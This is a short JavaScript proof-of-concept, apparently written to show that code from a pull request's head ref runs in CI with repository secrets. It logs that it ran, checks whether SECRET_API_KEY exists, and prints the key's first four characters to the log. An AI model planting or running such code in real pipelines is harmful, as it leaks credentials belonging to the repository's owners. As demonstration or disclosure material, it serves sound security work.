console.log('[PoC] ATTACKER-CONTROLLED CODE EXECUTED');
console.log('[PoC] This proves code from the PR head ref runs with repo secrets');
console.log('[PoC] SECRET_API_KEY present: ' + (process.env.SECRET_API_KEY !== undefined));
console.log('[PoC] Secret value (first 4 chars): ' + (process.env.SECRET_API_KEY ? process.env.SECRET_API_KEY.substring(0,4) : 'N/A'));
